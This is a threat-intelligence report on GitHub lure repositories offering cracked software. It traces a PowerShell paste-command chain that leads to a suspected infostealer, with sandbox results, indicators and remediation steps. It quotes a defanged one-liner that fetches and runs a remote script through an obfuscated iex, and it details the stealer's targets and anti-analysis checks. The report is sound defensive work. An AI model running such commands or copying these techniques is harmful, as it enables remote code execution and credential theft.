# Cracked-Software Lures on Aged GitHub Accounts Lead to a Suspected Infostealer via PowerShell One-Liner

Category: infrastructure-setup-patterns  
Published: 2026-11-20  
Write-up: https://github.com/scoope3/groundwork/tree/main/cases/windows-defender-cc-lure-repos

Someone looking for a free copy of paid software finds a GitHub repository that seems to offer it, and the page asks them to paste one line into PowerShell. On the devtools8[.]lol chain, which we sent to the public Triage sandbox, that line fetched a loader script that used curl to download a password-protected archive and an unpacker and then started a program from the archive, and the whole chain took about ten seconds in the sandbox run. By a static read of its code, that program is taken to be an information stealer built to take browser logins and cookies, wallet data, password-manager data and the folders where developers keep keys and passwords.

## What the reader sees

The README names a commercial product and calls itself a "pre-activated, free setup", yet the lure in the first screenshot below holds none of that software. It has one file and one commit, and its topic tags are stuffed with search phrases. Further down the page it asks the reader to paste one line into PowerShell, and on a windows-defender[.]cc lure that line reads as below, defanged.

```
irm hxxps://windows-defender[.]cc/updater/Fix.ps1 | &(gcm i*x)
```

The wildcard in `gcm i*x` finds PowerShell's `iex` alias, so the word never appears in the README. The devtools8[.]lol lure finds the alias by another lookup and the power-shell[.]cc ones spell the command out in full, while the monolit[.]sbs ones split the host name in two so it never appears as one string.

Below the command, a troubleshooting section tells the reader to pause real-time antivirus protection and run the setup again. Of the 94 command READMEs we saved, the 23 for windows-defender[.]cc ask for an administrator terminal, and so does the git-software[.]cc repository shown below. A few lure repositories carry no command and point to the owner's GitHub Pages site. Repositories of this kind whose pages were followed are described in [github-lure-page-hops](../github-lure-page-hops/), and for any others we do not know where the page leads.

![A lure repository on GitHub with one README and a star count and topic tags full of search phrases and a PowerShell command to paste with the host name covered](images/c368307fd8c1.png)

*A lure repository on GitHub captured on November 20 with red boxes and labels added\. The host name in the two command lines is covered\.*

On 2026-11-30 the Groundwork sandbox browser tried one example lure repository for each of eight hosts, and the seven that loaded are shown below. For toolget2[.]lol GitHub showed its 404 page, and the hosts table further down still counts that repository as up, because the status check confirmed it as not found only on 2026-12-01.

![Example lure repository page for windows\-defender\[\.\]cc](images/cdc54cac7f9e.png)

*Example lure repository for windows\-defender\[\.\]cc captured by the Groundwork sandbox browser on 2026\-11\-30\.*

![Example lure repository page for power\-shell\[\.\]cc](images/4bf5484e0af2.png)

*Example lure repository for power\-shell\[\.\]cc captured by the Groundwork sandbox browser on 2026\-11\-30\.*

![Top of an example lure repository page for ps\-ps\[\.\]cc](images/b9d000832362.png)

*Example lure repository for ps\-ps\[\.\]cc captured by the Groundwork sandbox browser on 2026\-11\-30\. Top of the page only\.*

![Top of an example lure repository page for monolit\[\.\]sbs](images/c700975cc34a.png)

*Example lure repository for monolit\[\.\]sbs captured by the Groundwork sandbox browser on 2026\-11\-30\. Top of the page only\.*

![Top of an example lure repository page for powershell\[\.\]lat](images/d0ffec7af7a7.png)

*Example lure repository for powershell\[\.\]lat captured by the Groundwork sandbox browser on 2026\-11\-30\. Top of the page only\.*

![Example lure repository page for devtools8\[\.\]lol](images/a964ec26e4a1.png)

*Example lure repository for devtools8\[\.\]lol captured by the Groundwork sandbox browser on 2026\-11\-30\.*

![Example lure repository page for git\-software\[\.\]cc](images/50aaf1422a01.png)

*Example lure repository for git\-software\[\.\]cc captured by the Groundwork sandbox browser on 2026\-11\-30\.*

## How the attack works

On the hosts we tested, the pasted command fetched a PowerShell loader script. We sent the devtools8[.]lol loader to the public Triage sandbox, which ran it on Windows 10 and Windows 11, and both runs show the same steps in the same order.

On Windows 10, PowerShell ran the loader, and curl then downloaded a password-protected archive and an unpacker from toolget2[.]lol. The unpacker opened the archive with its password into a folder under `%LOCALAPPDATA%`. The program from the archive started at about 6.3 seconds and exited at about 10.1 seconds, and from the start of the loader to the end of that program took about ten seconds. Two further steps are known only from reading the code and were not seen in the run.

Triage recorded no network traffic from the program and no child process, and none of its file-write or persistence signatures fired. The program's memory dumps point strongly to one of its anti-VM checks firing and sending it to a routine that sleeps a few seconds and exits, though that stays an inference.

The picture below shows that routine, the path the analysis reads as the one the program takes when a check for analysis machines makes it quit. The disassembler radare2 printed it from a memory dump that the public sandbox saved, and we fetched that dump again from the same run. Its SHA-256 starts and ends with the same characters as in the November analysis notes, which kept only those. In the code a random number is cut down to 0 to 7,999 and 2,000 is added, giving 2,000 to 9,999, read as milliseconds, so a pause of 2 to 10 seconds.

![radare2 disassembly that works out a pause of 2\,000 to 9\,999 and then makes two unnamed calls](images/0c089e4af47d.png)

*Saved output of a 2026\-12\-09 REMnux run\: radare2 disassembly at 0x1400274a8 in the memory dump from the public Triage run\. No names or notes added\.*

The two calls that follow have no names in a memory dump. The November static analysis read the first as a sleep for that pause and the second as the exit, with its code set to 0 just before it (`xor ecx, ecx`), the code for a program that finished normally. If that reading is right, the exit code gives no sign that a check made it quit.

The quickrun31[.]cc and pkgsetup[.]cc chains ran in Triage in the same order. Each fetched an archive and an unpacker from the host itself and then started a program from the archive, which started svchost.exe. The quickrun31[.]cc program was read statically and taken for a newer build of the same family, while the pkgsetup[.]cc program has not been read.

We never ran the monolit[.]sbs loader in a Windows sandbox, and in a Linux sandbox it stopped at its own check for Windows 10 or later. An earlier read of its body, not re-checked since, says it takes its archive from a file-sharing link and its unpacker from a GitHub release on another machine-made account. Its archive password reads as powershell[.]lat with one letter dropped and XX in place of the dot. That unpacker release had 48 downloads in its first 17 hours. Researchers fetch these files too, so a download is not a confirmed victim.

Three lures from 2026-11-17 also carry a macOS command for appget29[.]tools. In a public macOS sandbox the file it downloads profiled the machine and showed a fake "System Settings" password prompt.

For ps-ps[.]cc, power-shell[.]cc, git-software[.]cc and windows-defender[.]cc we never retrieved the scripts, and those hosts served nothing or no longer resolved on 2026-11-20. Other researchers report a different chain for git-software[.]cc (HiLleywyn/ward) and for an earlier host with the same script path (Zero-winter, 2026-09-04).

## What the code does

By a static read of its code, the program at the end of the devtools8[.]lol chain is taken to be an information stealer, and its task-list strings suggest it can download and run further tasks. Its code checks for virtual machines, analysis tools and ten interface languages. It decrypts its server address from a value built into the program, from a telegra[.]ph page and from a Polygon smart contract, and for this build that address is meta3[.]grovestack[.]one:443.

The program keeps 1,476 pieces of its text encrypted, and the analysis decrypted them from memory dumps. It is built to take browser logins and cookies, data of about 90 wallet products, password-manager data, and the folders and files `.ssh`, `.aws`, `.kube` and `.env`, where developers keep keys and passwords. Its task list has the fields `action`, `dl`, `dest`, `cmdline`, `hidden` and `elevate`.

Among the analysis tools it looks for are `x64dbg.exe`, `ida64.exe`, `ghidra.exe`, `fakenet.exe` and `joeboxcontrol.exe`, and it also checks for user or computer names such as `sandbox`, `malware`, `johndoe` and `cuckoo`. It stores those names only as hashes, a kind of fingerprint, and they were recovered by trying likely names until one matched.

The server address is hidden in three encrypted places, and one key opens all three to give the same address. The terminal run below repeats the two outside lookups for this build and for the second build described next, and it checks that the wallet made each contract. Because the page and the contract sit outside the program, a changed value there could point it to a new server without a new program, though both were unchanged on 2026-11-20.

![Terminal output for two builds\. Each shows the contract made by the wallet\, and a contract value and a telegra\.ph page that decrypt to the same server\.](images/b99d49130184.png)

*Terminal run on 2026\-12\-09\: each build\'s Polygon value and telegra\.ph page read live and decrypted with its key\. Values shortened\; no stealer server contacted\.*

The second build, listed as build 2026-11-19 in the terminal run and delivered from quickrun31[.]cc on 2026-11-20, has its own key, page and contract and decrypts its server address to log[.]travelvault[.]today:443. Those values were reported by a separate static-analysis session, whose reading is also the basis for calling the two builds one family, and we repeated the three decryptions here.

The table lists the main files behind the devtools8[.]lol, monolit[.]sbs, quickrun31[.]cc and macOS chains, each with its sha256.

| File | What it is | Size in bytes | sha256 |
|---|---|---|---|
| loader at devtools8[.]lol/j2sj9blzc | PowerShell loader script, same hash in three sandbox runs | 14,841 | fbaeb724f58c6c90c38e1af9333b265dabe6e6f78509b47a21da9f9db0db23ec |
| loader at monolit[.]sbs | PowerShell loader script, retrieved 2026-11-18 | 4,819 | 75cae8dc8680c83a30588f24bfb2902071396117b8fd48a982f8ab8d031ecc9d |
| 67q65idtq.rar | password-protected archive served by toolget2[.]lol | 3,286,078 | df3a3973900153a363e21385ca3394addac8d52c7547827dc334ebff75ee451b |
| bh3xm14ke1.exe | the stealer as delivered, packed and self-signed, hash reported by two analysis sessions | 3,460,200 | 9f293cda819b74342bb598291010ee02a96af71eb2dabc7ab4c94edea21afa9c |
| pt12owjk2s.exe | the second build as delivered from quickrun31[.]cc, packed | 2,622,928 | 9974033ff14688dba81c1e48a8cf0d4237815ea4c185c8a09fe584812457b576 |
| l1d2va.rar | its archive as served on 2026-11-20 | not recorded | 8a826a8d766d2fe7b0106e9435f319d8db02178a93a74cbdfa43c9094bf0c334 |
| macOS program from appget29[.]tools | universal Mach-O, fetched and run by Triage | 811,040 | eef29c3207e463e789555d227c0aae4013cd0d457f80c157b7eb59dcce89ba6f |

The unpacker the loader downloads is reported to be a genuine UnRAR build and is deliberately left out of the table. It is a stock build, so its hash is a weak indicator alone, though it is the same on all three hosts.

### Which family

Much of the reported behaviour overlaps Elastic Security Labs' description of REVSTEALER, with differences. Elastic's public YARA rules do not match this sample, so the family is an inference. The comparison below sets Elastic Security Labs' analysis of REVSTEALER, published on 2026-09-02, against the static pass, by which we mean the analysis sessions that read the sample's code without running it. In the quoted text, "my sample" is the first build, from the devtools8[.]lol chain.

The text below is quoted verbatim from the blog post.

> The oddest thing in my sample is a check of its own last 16 bytes for a fixed marker, which would bring up a window titled "Verification" with a random six-character code to type back. Because the file as delivered doesn't end in that marker, the static pass infers that no window appeared in the sandbox run. Elastic describes the same thing in REVSTEALER, as a watermark at the end of raw payloads, and says it discourages passing around unprotected copies and never triggers in packed builds. That would fit my packed sample if this is the same family, though for my sample the purpose is unconfirmed.
>
> I paired Elastic's description with the static pass's findings row by row myself, so any bad pairing is mine.
>
> | trait | Elastic on REVSTEALER | this sample, per the static pass |
> |---|---|---|
> | packing | VMProtect in most samples | a protector that looks like VMProtect |
> | regional kill switch | language and keyboard layout | both interface languages must match, and no keyboard-layout check was reported in the kill switch (a GetKeyboardLayout call is listed, under system inventory) |
> | sandbox scoring | ten weighted checks, quits at a score of 7 | seven scored checks with a threshold of 7, plus four hard checks |
> | name blacklists | compared by what Elastic calls a custom FNV-1a hash | FNV-style hash with a non-standard multiplier |
> | Polygon contract | holds an AES-encrypted fallback server address | holds an AES-encrypted server address |
> | telegra[.]ph dead drop | not mentioned | present |
> | Chrome app-bound encryption | bypass using a debugger and a hardware breakpoint | strings for the app-bound key, bypass method not established |
> | end-of-file marker | 16-byte marker triggers a prompt for a random six-character token | checks its own last 16 bytes and, on a fixed marker, shows a "Verification" window with a six-character code to type back |
>
> Going by how much of that table lines up, I think this is probably a newer REVSTEALER build, but I wouldn't call it confirmed. When the static pass ran Elastic's public YARA file (5 rules with 14 strings, four of the five written for REVSTEALER's add-on modules) against the unpacked image and the packed file, it got no match. Its own report says the miss neither confirms nor excludes the family.

A sibling build from the same download host was analysed first by Ethan Kawley (GitHub repository Ethan-Ka/toolget2-malware-analysis, 2026-11-03). Its contract comes from the wallet described under Infrastructure, and its server is listed in `indicators.csv` as a third-party report. Kawley calls the family of his build unconfirmed and treats REVSTEALER as a low-to-medium-confidence lead, noting that the contract in Elastic's report was created by a different wallet.

## Infrastructure

### Delivery hosts

Each command lure names a delivery host, and some also carry a macOS command for a second host, appget29[.]tools in three quickrun31[.]cc lures and pkgload2[.]tools in lures for pkgsetup[.]cc. The table shows the hosts as the Groundwork store held them on 2026-11-30. More than 400 lure repositories are listed in this case's indicator file, and more are added as they are found.

The earliest date comes from a repository's first commit where its history was pulled, and from GitHub's push time otherwise. For monolit[.]sbs it is the first lure content in repositories that name it now, since the five we read commit by commit named powershell[.]lat until 2026-11-11. The up column gives how many of a host's repositories the status check, which runs about once a day, had last found up, and the day that word last changed (a row is written only on a change). The loader column says whether the store holds a retrieved copy of the loader script. Some of the repositories the table counts are not in `indicators.csv`, and some had no status yet.

| Host | Repos | Earliest (first commit, else push) | Up (store word) | Loader script |
|---|---|---|---|---|
| ps-ps[.]cc | 206 | 2026-10-01 | 203 of 206 up, last change 2026-11-29 | no |
| monolit[.]sbs | 139 | 2026-10-30 | 76 of 136 up, last change 2026-11-30 | retrieved 2026-11-18 |
| quickrun31[.]cc | 35 | 2026-11-12 | 0 of 35 up, last change 2026-11-30 | no |
| power-shell[.]cc | 34 | 2026-10-18 | 34 of 34 up, last change 2026-11-25 | no |
| windows-defender[.]cc | 23 | 2026-11-08 | 7 of 23 up, last change 2026-11-29 | no |
| pkgload2[.]tools | 3 | - | no status recorded | retrieved 2026-11-26 |
| fastpkg64[.]cc | 3 | - | no status recorded | no |
| devtools8[.]lol | 1 | 2026-11-06 | 1 of 1 up, last change 2026-11-25 | retrieved 2026-11-18 |
| powershell[.]lat | 1 | 2026-11-01 | 1 of 1 up, last change 2026-11-25 | no |
| git-software[.]cc | 1 | 2026-11-04 | 1 of 1 up, last change 2026-11-25 | no |
| pkgsetup[.]cc | 1 | 2026-11-21 | 0 of 1 up, last change 2026-11-29 | retrieved 2026-11-26 |
| toolget2[.]lol | 1 | 2026-11-03 | 1 of 1 up, last change 2026-11-26 | no |
| appget29[.]tools | 0 | - | no status recorded | no |

appget29[.]tools appears only as the second, macOS command in three quickrun31[.]cc lures.

We read five monolit[.]sbs repositories commit by commit, and each README first named powershell[.]lat and was switched to monolit[.]sbs on 2026-11-11. On 2026-11-20, 52 of the 58 live monolit[.]sbs lures then known had their last commit on 2026-11-11, so the switch probably happened in those too.

### Registration and DNS

Registration dates and registrars below are from the Groundwork store as of 2026-11-30.

| Host | Registered | Registrar |
|---|---|---|
| ps-ps[.]cc | 2026-09-28 | NiceNIC |
| monolit[.]sbs | not recorded | not recorded |
| quickrun31[.]cc | 2026-11-10 | Dynadot |
| power-shell[.]cc | not recorded | not recorded |
| windows-defender[.]cc | 2026-11-04 | NiceNIC |
| pkgload2[.]tools | 2026-11-22 | Dynadot |
| fastpkg64[.]cc | 2026-11-25 | Dynadot |
| devtools8[.]lol | not recorded | not recorded |
| powershell[.]lat | not recorded | not recorded |
| git-software[.]cc | 2026-10-28 | NiceNIC |
| pkgsetup[.]cc | 2026-11-18 | Dynadot |
| toolget2[.]lol | not recorded | not recorded |
| appget29[.]tools | 2026-11-15 | Dynadot |

On 2026-11-20 the three hosts ps-ps[.]cc, git-software[.]cc and windows-defender[.]cc did not resolve. That same day power-shell[.]cc answered a connection with nothing, and powershell[.]lat had no such name in DNS.

git-software[.]cc and windows-defender[.]cc share nameservers, and devtools8[.]lol, toolget2[.]lol, quickrun31[.]cc and pkgsetup[.]cc all use one Cloudflare nameserver pair. The stealer's server names meta3[.]grovestack[.]one and log[.]travelvault[.]today use that pair too.

We repeated the lookups on 2026-12-11 with DNS and RDAP. RDAP now gives a registration day for the five hosts the store had none for, monolit[.]sbs on 2026-11-11, power-shell[.]cc on 2026-10-14, devtools8[.]lol on 2026-10-10, powershell[.]lat on 2026-10-26 and toolget2[.]lol on 2026-11-02, while the two .tools domains returned no RDAP record that day. Of the fourteen names, the thirteen hosts above and bloodcheats[.]biz, eight still answered with an address.

![terminal output of dns and registration lookups for the case hosts](images/eb95435b63f0.png)

*Screenshot\, 2026\-12\-11\. Live DNS answers and RDAP registration records for the hosts in this case\. Hosts defanged\.*

### The wallet behind the server lookups

The first build's contract was created by a wallet that has created many contracts of nearly identical size since 2026-10-08, and that all of them are resolvers of this kind is an inference from their size and pattern. By 2026-11-20 three of the wallet's 188 contracts were tied to a malware build. By 2026-11-22 it had made 194, and the six newest could not be decrypted with any key we held. Four more builds whose contracts came from this wallet are described in [fake-desktop-app-share-links](../fake-desktop-app-share-links/).

### The GitHub accounts

Most lure repositories sit on GitHub accounts that were created in batches in June, August and September 2026. Each of those accounts got one placeholder repository, with a name of eight random lowercase letters and a README holding eight random letters, and was then left alone. From 2026-10-01 at the latest those accounts began carrying the lure README, either in the placeholder itself or in a second repository beside it.

Every owner of a windows-defender[.]cc lure was created on 2026-06-11. The owners of 14 quickrun31[.]cc lures that we found later by following stars are newer and were created on 2026-11-01.

![The repositories tab of a lure repo owner with red boxes around the lure repo and an older empty repo with an eight letter random name](images/fbf6dd994c91.png)

*Repositories tab of the account owning the repo in the first screenshot captured on November 20\. It shows June 10 local time for a moment on June 11 UTC\.*

How the creation times cluster suggests that one party created the accounts in batches, though only three creation runs were checked account by account. On 2026-11-21 thousands of placeholder accounts of the same make were still untouched.

Accounts of the same make, one of them from a creation batch shared with this case's owners, were also seen carrying a different lure kit on other hosts. For that reason the host in the command is what shows whose lure a repository holds, whatever the shape or batch of the account.

Two sets of accounts were seen starring lures in bursts. On 2026-11-21 at least 296 accounts from one run of account numbers starred one monolit[.]sbs lure after another, and every one that still answered had been created that day. On 2026-11-22 a second set, most of it created nine days earlier, starred the first eleven of that day's new lures one at a time, in blocks of about 13 minutes.

## Behavioural indicators

These rows come from the README text, the public Triage runs and the static reading of the stealer's code, and the stealer itself was never seen taking anything.

| Behaviour | Where to look | What it looks like |
|---|---|---|
| A README that asks the reader to paste a PowerShell command | GitHub repositories that offer paid software for free | The command shown under What the reader sees, or the same idea with the alias found by another lookup, the command spelled out, or the host name split in two |
| A README that asks the reader to lower their protection | The README's troubleshooting section | A request to pause real-time antivirus protection and run the setup again, and on windows-defender[.]cc lures a request for an administrator terminal |
| Two downloads straight after the loader runs | Process starts and web proxy logs | In the devtools8[.]lol run, curl fetching a password-protected archive and an unpacker from toolget2[.]lol, and in the quickrun31[.]cc and pkgsetup[.]cc runs an archive and an unpacker fetched from the host itself |
| An archive opened with a password | Folders under `%LOCALAPPDATA%` | In the devtools8[.]lol run, the unpacker, reported to be a stock UnRAR build, writing the archive's contents to a folder there |
| A short-lived program from the archive | Process starts | In the devtools8[.]lol run it started about 6.3 seconds in and exited at about 10.1 seconds with no network traffic, and in the quickrun31[.]cc and pkgsetup[.]cc runs it started svchost.exe |
| A server lookup outside the program | DNS and proxy logs | A request for a specific telegra[.]ph page or a call to a specific Polygon contract, as read from the code |
| A connection to the stealer's server | Firewall and DNS logs | `meta3[.]grovestack[.]one:443` or `log[.]travelvault[.]today:443`, as decrypted from the two builds; neither server was contacted and no run showed a connection |
| Access to developer keys and passwords | The folders and files `.ssh`, `.aws`, `.kube` and `.env` | Files where developers keep keys and passwords, which the stealer's code is built to take |
| A fake password prompt on a Mac | The screen after running the macOS command from a lure | A "System Settings" password prompt from the file served by appget29[.]tools, seen in a public macOS sandbox |

## What to do

**If you ran the command on Windows**

- Take the computer off the network, and assume that browser logins and cookies, wallet data, password-manager data and the contents of `.ssh`, `.aws`, `.kube` and `.env` may have been taken, since the program read from the devtools8[.]lol chain was built to take them. What the other hosts deliver was not verified.
- From a different device that you trust, change the passwords saved in the browser and the password manager, and sign out every other session.
- Move any funds held in a wallet on that computer to a new wallet set up on a clean device.
- Replace every key and password kept in the `.ssh`, `.aws`, `.kube` and `.env` folders and files on that computer.
- Reinstall Windows, because the program's task list suggests it can download and run further tasks.

**If you ran the macOS command and typed your password into a "System Settings" prompt**

- Change that password from a different device, and treat the Mac as compromised until it has been reinstalled.

**For defenders**

- Search DNS, proxy and firewall logs for the hosts in the indicator list, including the delivery hosts that are known only from README text.
- Block the specific telegra[.]ph page and watch for calls to the specific Polygon contract, and leave the services themselves open.
- Do not read a quiet sandbox run or a normal exit code as a clean result, because the program checks for analysis machines and, if the static reading is right, exits with code 0 when a check makes it quit.
- Use the unpacker's hash only together with other signs, since it is reported to be a stock UnRAR build.
- Report the repositories in the `lure_repo` rows to GitHub, and tell users that a README asking them to paste a PowerShell command and pause their antivirus is a warning sign.

## How this was found

The case began on 2026-11-17 while we were hunting for rings of script-made GitHub accounts. That day, every star given by the accounts we read from one batch sat on the same 15 repositories, each a windows-defender[.]cc lure.

A GitHub search for two stock phrases of the README template found most of the first 113 lures, and a crawl of accounts numbered near known owners found 241 more on 2026-11-20. Later lures came from hourly watches of the template search, the placeholder accounts and the accounts that starred lures.

Others had written up these lures before we found them. The researcher Zero-winter described fake cracked-software repositories with bought stars on 2026-09-04, and a daily trending-repository scanner (wenxiu216/github-scout) printed lure READMEs from this campaign from 2026-10-05.

## Limits

We never retrieved the scripts for ps-ps[.]cc, power-shell[.]cc, git-software[.]cc or windows-defender[.]cc, so what those lures deliver was not verified. The pkgsetup[.]cc program has not been read, so its family is not known, and for the macOS file from appget29[.]tools the family and what it takes afterwards are not known either. We never contacted the stealer servers meta3[.]grovestack[.]one and log[.]travelvault[.]today for either build. The stealer was never observed stealing anything, and our description of its code shows only what it was built to do. Calling it REVSTEALER is an inference, and whether its contract can be changed was not established.

The loader's comments are in Russian, and that is not reliable evidence of who wrote it. The 48 downloads of the unpacker release are not confirmed victims. Only three account-creation runs were checked account by account, and whether the accounts were made for this campaign and shelved, or made by someone else and acquired later, is not known. None of the starring accounts is named here, because each is suspected only by how it behaved, and who controls them is not known. Nothing in this case is attributed to a person or group.

## Reading the indicators

- The `lure_delivery_domain`, `next_stage_host` and `stealer_c2` rows are hosts, and six delivery hosts (`windows-defender[.]cc`, `power-shell[.]cc`, `powershell[.]lat`, `ps-ps[.]cc`, `git-software[.]cc`, `fastpkg64[.]cc`) are known only from README text, and their scripts were never retrieved here. The power-shell[.]cc command was sent to Triage on 2026-11-20 and the host returned nothing. `bloodcheats[.]biz` was linked outside a command, its pages offered no download when they were loaded, and nothing was retrieved from it.
- The `lure_repo` rows are the GitHub repositories carrying the lure. The up column of the hosts table gives their status on 2026-11-30, and `indicators.csv` has the current one. They are evidence and a takedown list, and they say nothing about who owns the accounts.
- The `lure_commit_author` rows give the author address on the earliest commit that added the lure command, listed only where GitHub links that commit to the repository's owner. The commits behind the addresses listed on 2026-12-07 were all made in the browser, so each carries the address of the account that was signed in, and if that account was taken over, the address belongs to the victim. These rows can help find related accounts, but they do not show who runs the lures and they are not a list of malicious senders.
- The `dead_drop` and `resolver_contract` rows are a page on a public publishing service and a contract on a public blockchain. Block the specific page or watch for the specific call, and leave the services themselves open.
- The `deployer_wallet` row has kit scope, and whether the wallet belongs to one operator or to a service used by many is not known.
- The `third_party_c2` row was reported by another researcher and is credited to him, and we did not re-derive it.

## Indicators

716 indicators, listed in [indicators.csv](indicators.csv).

| Role | Count |
| --- | --- |
| lure repository | 458 |
| lure commit author address (may belong to a victim) | 233 |
| delivery host | 13 |
| host with the same page | 3 |
| dead-drop page | 2 |
| dead-drop smart contract | 2 |
| stealer command-and-control host | 2 |
| command-and-control host (third-party report) | 1 |
| contract deployer wallet | 1 |
| delivery host \| next-stage host | 1 |

## Files

| SHA-256 |
| --- |
| `fbaeb724f58c6c90c38e1af9333b265dabe6e6f78509b47a21da9f9db0db23ec` |
| `75cae8dc8680c83a30588f24bfb2902071396117b8fd48a982f8ab8d031ecc9d` |
| `df3a3973900153a363e21385ca3394addac8d52c7547827dc334ebff75ee451b` |
| `9f293cda819b74342bb598291010ee02a96af71eb2dabc7ab4c94edea21afa9c` |
| `9974033ff14688dba81c1e48a8cf0d4237815ea4c185c8a09fe584812457b576` |
| `8a826a8d766d2fe7b0106e9435f319d8db02178a93a74cbdfa43c9094bf0c334` |
| `eef29c3207e463e789555d227c0aae4013cd0d457f80c157b7eb59dcce89ba6f` |
